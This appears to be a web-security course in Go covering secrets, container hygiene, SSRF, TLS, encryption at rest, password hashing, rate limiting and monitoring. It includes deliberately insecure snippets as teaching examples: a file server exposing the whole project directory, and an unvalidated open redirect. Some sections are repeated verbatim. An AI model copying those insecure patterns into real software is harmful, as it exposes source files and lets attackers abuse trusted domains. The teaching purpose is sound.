The client and your logs cross different trust boundaries. Users need a low-detail failure message and a safe next step. Developers need enough server-side context to debug.

```go
// fixed: logs the details and returns a generic response
func writeInternalError(responseWriter http.ResponseWriter, err error) {
    slog.Error("request failed", "error", err)
    http.Error(responseWriter, "Something went wrong", http.StatusInternalServerError)
}
```

The generic "Something went wrong" response is not about hiding that a failure happened. It's about keeping private diagnostics on the server, where they belong. You can often provide a safe next step, like "Please try again later" or "Contact support if the problem persists," but never include the raw stack trace.

### Global Error Handling

A safe error response is useless if one forgotten handler lets a panic escape. In Go, recovery middleware gives you one final boundary between unexpected failures and public responses.

Install a deferred function before calling the next handler. If downstream code panics, recover can capture the value so the middleware can log it and return a generic response:

```go
func recoverPanics(next http.Handler) http.Handler {
    return http.HandlerFunc(func(responseWriter http.ResponseWriter, request *http.Request) {
        defer func() {
            if recovered := recover(); recovered != nil {
                slog.Error("unhandled panic", "value", recovered)
                http.Error(responseWriter, "Something went wrong", http.StatusInternalServerError)
            }
        }()

        next.ServeHTTP(responseWriter, request)
    })
}
```

### Sanitizing Logs

Logs are great for observability, but they shouldn't be treated like a vault. They often outlive the requests that produced them, get copied into third-party tools and backups, and are readable by more people than the production database.

Of course, you should always do your best to keep logs private, but you should also avoid putting secrets in logs in the first place.

## Managing Secrets

### Managing Secrets

A secret is any value that grants access, signs data, or proves identity. If an attacker steals one, they don't need to break in... they can just use the credential. Common secrets include:

- API keys
- Database credentials
- OAuth client secrets
- Session and JSON Web Token signing keys
- Webhook signing secrets

### Injecting Secrets at Runtime

Apps need secrets at runtime, but those secrets shouldn't live in source code. A common approach is to inject them through environment variables.

Centralizing required configuration gives every secret the same validation behavior:

```go
func requireEnvironmentVariable(environment map[string]string, name string) (string, error) {
    value := environment[name]
    if value == "" {
        return "", fmt.Errorf("missing required environment variable: %s", name)
    }
    return value, nil
}
```

### Protecting Secrets

Moving a secret out of source code is only the first step. Local files that contain injected secrets also need to stay out of version control.

As a general rule, environment files should be ignored:

```sh
.env*
!.env.example
```

A committed .env.example conventionally documents the expected names with dummy values:

```sh
APP_ORIGIN=http://localhost:3030
PAWPAL_API_KEY=replace_with_your_pawpal_api_key
```

Developers can copy that template to .env and supply their own local values. In Go, a package such as godotenv can read the file during startup. Load .env first and then overlay the process environment so an explicitly injected value takes precedence.

```sh
openssl rand -hex 32
```

### Build Artifacts and Deployment Hygiene

A production container should contain what the app needs to run and not much else. Extra tools and files increase image size and give an attacker more to work with.

This Dockerfile builds and runs a Go app in one image:

```dockerfile
FROM golang:1.27.0-alpine

WORKDIR /app
COPY . .
RUN go build -o server ./cmd/server
CMD ["./server"]
```

Build Artifacts and Deployment Hygiene
A production container should contain what the app needs to run and not much else. Extra tools and files increase image size and give an attacker more to work with.

This Dockerfile builds and runs a Go app in one image:

```dockerfile
FROM golang:1.27.0-alpine

WORKDIR /app
COPY . .
RUN go build -o server ./cmd/server
CMD ["./server"]
```

It copies the entire build context and leaves the compiler, module cache, and source code in the production image. A multi-stage build can compile the binaries separately and copy only runtime artifacts into a smaller final stage:

- RUN CGO_ENABLED=0 go build -trimpath -o /out/server ./cmd/server: The build stage compiles the Go binary and puts in /out/server
- COPY --from=build /out/server ./server: The runtime stage copies the binary from the build stage to the runtime stage.

### Limiting Build Context

A .dockerignore file removes files from the build context before Docker sends it to the builder. Ignored local data never becomes available to Dockerfile instructions.

A useful ignore file targets files that are local, generated, sensitive, or irrelevant to production, not source files the build needs:

```dockignore
.env*
.git/
tmp/
*.log
data/*.sqlite*
data/uploads/*
!data/uploads/sample-document.pdf
```

The Dockerfile and .dockerignore solve different problems:

- .dockerignore controls what the builder can see.
- The Dockerfile controls what is copied into each image stage.

### Source Code and Config Leaks

A web server can expose source code and configuration simply because its static-file boundary is too broad. Imagine a Go app that serves the entire working directory:

```go
fileServer := http.FileServer(http.Dir("."))
mux.Handle("GET /", fileServer)
```

That might make /web/public/logo.png available, but it can also expose /go.mod, application source, and other project files.
Serve a deliberately curated directory instead:

```go
publicFiles := http.FileServer(http.Dir("web/public"))
mux.Handle("GET /", publicFiles)
```

A URL prefix does not narrow the filesystem root by itself. Mounting the first handler under /assets/ would still publish files from .; it would only change the URLs used to reach them.

### Public File Leaks

Imagine a recipe app that correctly limits static serving to web/public/, but leaves web/public/internal-config.json inside that directory. Derp.

You could add special-case handler logic that blocks that one filename. But then the security boundary depends on logic someone might forget to preserve. Remove private data from the public directory entirely. It's simpler, and simpler is easier to keep secure.

### Server-Side Request Forgery

Servers can often reach systems that a visitor's browser can't: loopback interfaces, private networks, and cloud infrastructure endpoints. Server-side request forgery (SSRF) happens when an attacker tricks a server into sending a request that borrows that privileged network position.

### Defending Against SSRF

The safest SSRF defense is to avoid arbitrary destinations. If an app needs images from one provider, accept HTTPS URLs for that exact host and reject everything else.

```go
func allowedURL(rawURL string) (*url.URL, bool) {
    parsed, err := url.Parse(rawURL)
    if err != nil || parsed.Scheme != "https" {
        return nil, false
    }
    if parsed.User != nil || parsed.Host != "images.example.com" {
        return nil, false
    }
    return parsed, true
}
```

### Open Redirects

An open redirect sends a user to a destination supplied by the requester. Unlike SSRF, the server isn't fetching the destination itself. The app is lending its trusted domain to an attacker-controlled redirect.

Imagine a conference site that carries a returnTo value through login and redirects to it afterward:

```go
returnTo := request.FormValue("returnTo")
http.Redirect(responseWriter, request, returnTo, http.StatusFound)
```

### Risks of Dependencies

Modern apps depend on code their teams didn't write, and each dependency can bring transitive modules, maintainers, release processes, and new code into your security boundary.

A transitive dependency is a module required by one of your dependencies rather than directly by your app. It can be several levels deep.

### Auditing Dependencies

Go provides separate checks for module integrity, module hygiene, and known vulnerabilities.

```sh
go mod verify
go mod tidy -diff
go run golang.org/x/vuln/cmd/govulncheck@latest ./...
```

- go mod verify checks that downloaded module content still matches the recorded hashes.
- go mod tidy -diff reports whether the module files, go.mod and go.sum, need any changes. Running it without -diff would also make those changes.
- govulncheck compares the application's reachable code with published Go vulnerability data.

### Dependency Maintenance

A security check helps only when it runs regularly and someone responds to its results. Continuous integration can enforce the same Go checks on every push and pull request:

```yaml
name: Go checks

on:
  push:
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd # v6.0.2
      - uses: actions/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e # v7.0.0
        with:
          go-version-file: go.mod
          cache-dependency-path: go.sum
      - run: go test ./...
      - run: go vet ./...
      - run: go run golang.org/x/vuln/cmd/govulncheck@v1.7.0 ./...
```

## Secure transtport

### TLS

TLS, short for Transport Layer Security, protects data while it moves between two network endpoints.

The most common place you'll see TLS is HTTPS – Hypertext Transfer Protocol Secure. The "Secure" part is TLS. If you've used the internet today, you've used TLS, whether you knew it or not.

Without TLS, an attacker who can observe the traffic – on the same Wi-Fi network, at an ISP, or at another network hop – can read login credentials, session cookies, and API responses. They can also tamper with requests and responses. TLS is not optional when sensitive data crosses the network.

### HTTPS

HTTPS carries ordinary HTTP messages through TLS. Paths, headers, and body content are protected between the TLS endpoints. Some connection metadata, like the destination IP and sometimes the hostname, may remain visible.

#### TLS at the Proxy

It's super common for production webapps to sit behind a reverse proxy that terminates TLS before traffic reaches the app server. The proxy owns the public HTTPS policy and forwards requests to the app over a trusted private network.

Caddy can obtain and renew certificates, redirect HTTP to HTTPS, and forward requests with a small configuration:

```sh
tickets.example.com {
  header Strict-Transport-Security "max-age=31536000; includeSubDomains"
  reverse_proxy 127.0.0.1:4000
}
```

### Certificates and Trust

Encryption isn't helpful if your encrypted connection is with an attacker! In TLS, an X.509 certificate binds a public key to a domain identity. When a browser connects to wikipedia.org, it checks:

- wikipedia.org appears in the certificate's Subject Alternative Names
- The certificate is currently within its validity period
- The certificate chain leads back to a trusted root Certificate Authority (CA)
- The server proves it controls the matching private key during the TLS handshake

If any check fails, the browser shows a warning or blocks the connection entirely.

## Encrypting Data at Rest

### Encrypting Data at Rest

HTTPS protects data in transit. It does nothing once the data is stored.

If someone steals a database file, uploaded document, or backup, encryption at rest can prevent them from reading it without the key. If you're storing especially sensitive values in a database, like a user's API key or shipping details, consider field-level encryption.

### Authenticated Encryption

AES-GCM is a type of authenticated, symmetric encryption. It provides:

- Confidentiality: The plaintext becomes unreadable ciphertext.
- Integrity: An authentication tag detects changes to the encrypted value.

## Secure storage

### Encrypting Data at Rest

HTTPS protects data in transit. It does nothing once the data is stored.

If someone steals a database file, uploaded document, or backup, encryption at rest can prevent them from reading it without the key. If you're storing especially sensitive values in a database, like a user's API key or shipping details, consider field-level encryption.

#### Authenticated Encryption

AES-GCM is a type of authenticated, symmetric encryption. It provides:

- Confidentiality: The plaintext becomes unreadable ciphertext.
- Integrity: An authentication tag detects changes to the encrypted value.

#### Encrypting Data at Rest

HTTPS protects data in transit. It does nothing once the data is stored.

If someone steals a database file, uploaded document, or backup, encryption at rest can prevent them from reading it without the key. If you're storing especially sensitive values in a database, like a user's API key or shipping details, consider field-level encryption.

#### Authenticated Encryption

AES-GCM is a type of authenticated, symmetric encryption. It provides:

- Confidentiality: The plaintext becomes unreadable ciphertext.
- Integrity: An authentication tag detects changes to the encrypted value.

#### The Encrypted Payload

When you encrypt a value with AES-GCM, it produces three pieces that need to stay together:

The ciphertext, which replaces the plaintext

- A 12-byte nonce, also called an initialization vector (IV)
- A 16-byte authentication tag, which detects tampering

The nonce and authentication tag aren't secrets, so you can just store them alongside the ciphertext. The 32-byte AES-256 key is the secret.

Every encryption that uses the same key needs a unique nonce. Reusing a GCM nonce can destroy both confidentiality and integrity, so generate a fresh one with crypto/rand each time you encrypt:

```go
block, err := aes.NewCipher(key[:])
if err != nil {
    return err
}
aead, err := cipher.NewGCM(block)
if err != nil {
    return err
}
nonce := make([]byte, aead.NonceSize())
if _, err := rand.Read(nonce); err != nil {
    return err
}
sealed := aead.Seal(nil, nonce, plaintext, nil)
```

Go's GCM implementation appends the authentication tag to the ciphertext returned by Seal. Decryption reconstructs that sealed value and calls Open, which returns an error if the key, nonce, ciphertext, or tag is wrong.

The helper should accept byte slices instead of strings so it can later protect JSON, database fields, and binary files without changing cryptographic formats.

### Key Management and Rotation

Encrypted data is only as safe as the key used to encrypt it. But a single unversioned key means replacing it makes every value encrypted with the old key unreadable!

Instead, use a keyring. This isn't as complex as it sounds: start with one key and call it version 1 (v1):

```sh
DATA_ENCRYPTION_ACTIVE_VERSION=v1
DATA_ENCRYPTION_KEY_V1=<64 hex characters>
```

### Password KDFs

Passwords should never be stored in plaintext... but even hashing them isn't always enough.

If attackers steal your password hashes, they can test guesses offline on their own hardware with no rate limit. A fast general-purpose hash function like SHA-256 lets them rip through candidates, making SHA-256 a terrible password-storage choice.

#### Make Each Guess Expensive

A password key derivation function is designed to be expensive. For example, Argon2id consumes both CPU time and memory, making large batches of offline guesses much more costly.

Go's golang.org/x/crypto/argon2 package exposes the low-level derivation function. Bearly Secure must generate a random salt and derive the key explicitly:

```go
salt := make([]byte, 16)
if _, err := rand.Read(salt); err != nil {
    return "", err
}
derivedKey := argon2.IDKey([]byte(password), salt, 2, 19*1024, 1, 32)
```

### Salts

Two people should be allowed to choose the same password, but they should not end up with the same stored hash.

Without a salt, identical passwords produce identical hashes. A database leak would reveal which accounts share a password and let an attacker reuse the same precomputed guesses against every matching row.

### Argon2 Parameters

Using Argon2id is great, but its "cost" parameters determine how expensive each password guess actually is, and you need to get them right:

- Memory cost (m) is the amount of memory used by one hash, measured in KiB.
- Time cost (t) is the number of passes over that memory.
- Parallelism (p) is the number of computational lanes.

### Encrypted Files

Imagine a payroll service that stores employee tax documents as ordinary files. If an attacker copies its disk, backup, or storage snapshot, they get every document in plaintext.

If you're storing sensitive documents, encrypt them at rest.

#### Encrypt Before Writing

The safest way to handle the storage sequence is:

- Validate the plaintext file while it is still in memory.
- Encrypt its bytes with the active key from the keyring.
- Serialize the key version, nonce, authentication tag, and ciphertext.
- Write only that serialized encrypted payload to storage.

## DDoS

### DoS

A Denial-of-Service (DoS) attack isn't like most "hacks"... it has nothing to do with "breaking in." It's about overwhelming a system so its regular users can't use it.

Attackers use DoS for extortion, sabotage, or distraction while they exploit another vulnerability.

A "regular" DoS attack comes from a single source. It's a flood of requests – sometimes hundreds, thousands, or even millions per second – that can overwhelm your server's ability to respond to anything else.

### Rate Limiting

Rate limiting sets a maximum number of requests within a time window. For example, you might allow each customer to generate five reports per minute.

Once the limit is hit, reject new requests with 429 Too Many Requests and a Retry-After header. If you've ever used an AI provider, you've probably seen these... a lot.

Failing intentionally with an error message is much better than letting the server actually run out of resources and crash.

#### Choosing a Limiter Key

Rate limits are applied based on who is making the request:

- User ID – usually the best option for authenticated endpoints
- API key – great for machine-to-machine APIs
- IP address – useful before authentication, but shared networks can cause false positives

### Protecting Auth from Abuse

Login and password-reset routes are unauthenticated and expensive, making them natural brute-force and credential-stuffing targets.

### Throttling Requests

Throttling and rate limiting are often used interchangeably... but when we get super picky about definitions, they're a bit different.

- Rate limiting is a per-client allowance
- Throttling is a shared processing ceiling for an expensive operation

Throttling is useful when expensive work or a fragile downstream system can saturate under traffic spikes. For example, on Boot.dev we generate preview images for profile pages, but if 1000 users all request a new image at the same time, our image service throttles the requests to avoid becoming overwhelmed.

### Queuing Work

A throttle limits how quickly work begins by delaying or rejecting excess requests. A queue accepts work now and holds onto it for later processing.

Throttling is the right answer when the client needs an immediate response, but queuing is usually the better choice when the work can be done asynchronously.

### Resource Limits

Rate limiting controls how often a client can call your API. Resource limits control how much work a single request can demand. For example:

- Request body size – limit the size of incoming JSON or file uploads
- Processing time – set a maximum time for database queries or third-party API calls
- Result size – cap the number of items returned in a list or the size of a generated report

### Timeouts

Requests that take too long hold connections open and consume server resources, making DoS attacks much more effective. Go's http.Server exposes separate timeouts for each phase of a connection:

```go
server := &http.Server{
	Addr: ":3030",
	Handler: handler,
	ReadHeaderTimeout: 10 * time.Second,
	ReadTimeout: 30 * time.Second,
	WriteTimeout: 30 * time.Second,
	IdleTimeout: 120 * time.Second,
}
```

### Usage Quotas

Rate limits cap short-window activity, like "10 requests per minute," while quotas cap sustained usage, like "1,000 exports per month." The first protects your server from being overwhelmed right now; the second limits cost and abuse over time.

Modern web apps often trigger expensive work behind the scenes: sending emails, generating PDFs, calling third-party APIs, running AI inference, or processing payments. Quotas put a ceiling on that cost.

Good candidates include email sends, SMS messages, AI completions, image generation, and report exports. They're either expensive per unit or abusable at volume... but usually both.

### DDoS

A Distributed Denial-of-Service (DDoS) attack is much harder to deal with than a regular DoS, because traffic comes from many different sources, often thousands or millions of IP addresses. You can't just block them all, and even if you could, new ones pop up immediately. Typical signals of a DDoS are:

- Sudden traffic from unrelated IPs – no geographic or referral pattern consistent with a real event
- Repeated hits to the same expensive endpoint – report generation, search, or export endpoints called at high frequency
- Low session completion – high request rate but almost no follow-through actions
- Requests that skip normal user flow – hitting authenticated endpoints without a prior login sequence

### Bot Detection

Bot detection can reduce automated abuse of application features, but it neither stops every unwanted bot nor absorbs a DDoS flood. These checks only run after traffic reaches your application, and legitimate crawlers, monitors, and API clients can look automated too.

#### Risk Signals

Good detection combines multiple weak signals. Any single signal is noisy – a high request rate could be a bot or a legitimate power user. Multiple signals together are more useful:

- Rate pattern – requests per minute from the same source, burstiness, and timing regularity
- IP and ASN reputation – known bad actors, cloud provider exit nodes, and residential proxy ranges
- User agent and header consistency – automated clients often send incomplete or inconsistent headers
- Behavioral patterns – session completion rate, navigation sequence, timing between actions

### CAPTCHA

A CAPTCHA is an anti-automation challenge for requests that are suspicious but not risky enough to block outright.

A CAPTCHA can reduce automated abuse of a form, but it does not absorb a DoS flood. The request still reaches your infrastructure before the challenge is evaluated.

## Observability

### Observability

If you're learning about an attack from your own users (or worse, TechCrunch), you've done something horribly wrong.

Many attacks start with indicators: more failures than normal, odd timings, repeated requests that don't quite look human. Good logs and metrics are how you notice those patterns before too much damage is done.

#### Logs and Metrics

- Logs answer what exactly happened – which user, which IP, which endpoint, what outcome. They're queryable records you can search during an investigation.
- Metrics answer how often something is happening and whether it's normal. They're aggregated counts and rates that you can graph and alert on.

A useful security log entry includes enough context to reconstruct what happened without exposing sensitive data. It should include things like:

- timestamp
- endpoint or action
- outcome
- user ID (not email)
- source IP
- request ID

It should exclude or redact:

- passwords
- tokens
- full request bodies
- any other PII you don't need for the investigation

#### Suspicious Patterns

A single failed login is no big deal, but 3,821 failed logins from the same IP in a single minute are likely a sign of a brute-force attack:

```sh
2024-05-10T09:12:01Z login_attempt outcome=failure userId=null ip=203.0.113.10
2024-05-10T09:12:03Z login_attempt outcome=failure userId=null ip=203.0.113.10
2024-05-10T09:12:05Z login_attempt outcome=failure userId=null ip=203.0.113.10
2024-05-10T09:12:07Z login_attempt outcome=failure userId=null ip=203.0.113.10
```

### Alerts

Alerts tell you when a monitored condition needs attention. They can come from metrics, logs, or other events. For example, you might want a Slack bot to ping your on-call engineer(s) when:

- Your login failure rate exceeds 5% for more than 5 minutes
- Your password reset endpoint is called 10 times in a single minute
- Your "export all contacts" handler receives more than 3 invalid-password attempts in 30 minutes

When an alert fires, the on-call engineer needs to actually know what to do. They should have documentation or tools that help them:

- Meaning – one sentence explaining the condition
- First steps – check this dashboard, run this query, look at this log
- Common causes – deployment just went out, database connection pool exhausted, third-party API down
- Escalation – who to contact if the first responder can't resolve it

### Responsible Disclosure

Sometimes the person who finds a vulnerability in your system is not an attacker. It might be a security researcher, an employee, or just someone who wants to make a responsible disclosure.

How you handle that report will determine whether you fix the issue quietly or your boss hears about it through an X post.

#### Publish a Security Policy

If someone finds a bug in your application, they need an easy way to tell you. RFC 9116 standardizes a security.txt file served at /.well-known/security.txt, something like:

Contact: mailto:security@example.com
Policy: https://example.com/security-policy
Expires: 2027-02-06T00:00:00.000Z

Contact and Expires are required. Policy is optional, but useful when you publish disclosure guidance. The Expires field marks when the document becomes stale, and RFC 9116 recommends setting it less than a year in the future. Update it before then! Without security.txt, researchers are left digging around your (probably terrible) marketing website for a contact form.

### Damage Control

When an incident is active, the first thing to do is limit the damage fast. You don't need a perfect explanation, you don't need to figure out who's to blame, and you don't need to opine about how this could have been avoided. Just stop the bleeding.
